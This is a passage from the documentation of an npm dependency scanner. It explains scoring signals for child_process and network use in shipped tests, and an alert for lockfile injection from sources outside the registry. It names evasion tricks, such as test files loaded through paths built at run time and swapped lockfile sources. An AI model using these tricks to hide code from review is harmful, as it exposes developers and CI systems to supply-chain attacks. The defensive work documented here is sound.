- **When it does not apply:** the file is also loaded by `main`, `exports`, `module` or `browser` (directly or through a relative `require`/`import`), runs at install time, or the package is command-line only (no library code). In those cases the 30-point signal stays.
- **Legitimate when:** almost always; CLIs run commands and use the network by nature.
- **What to do:** if the project does not use the executable (no `package.json` script calls the command), the risk is low. If it does, the executable runs in your terminal and in CI: review it like the other alerts.

---

### `new-test-behavior`
**5 points.** The new version started using `child_process` or the network, but **only in tests, examples or benchmarks** shipped with the package (`test/`, `__tests__/`, `bench/`, `examples/`, `fixtures/`, `*.test.js`, `*.spec.js`) that nothing in the package loads. It replaces the 30-point `new-child_process`/`new-network`.

- **Example:** `@fastify/error` 4.2.0 shipped `test/instanceof.test.js`, which uses `child_process` to run the test itself. No file in the package loads that test. It used to be HIGH 65; with this signal it is MEDIUM.
- **When it does not apply:** the file is loaded by `main`, `exports`, `module`, `browser` or `bin` (directly or through a relative `require`/`import`), or runs at install time. Then it is no longer "just a test" and the 30-point signal stays. The use of `child_process` or the network still counts in the regular signal (`child_process`, `network`).
- **Legitimate when:** almost always; older packages, or packages without a `files` field, publish the whole test folder.
- **What to do:** check that no file loads the test through a path built at run time (`require(path.join(__dirname, "test", x))`). If it is only the test, approve it.

---

## Outside the registry

This is not a scored signal: it shows up separately, at the top of the PR comment.

A dependency that **now comes from outside the npm registry** (`resolved` replaced by a custom URL, a git repository, a loose tarball) cannot be analyzed. Changing a package's source in the lockfile is a classic way to inject code through a PR (_lockfile injection_). That is why this alert fails `--fail-on`.

- **Legitimate when:** the project intentionally switched to a fork on GitHub or a private registry.
- **What to do:** check the URL. If it is intended, approve with `npm-guard allow package@version`.
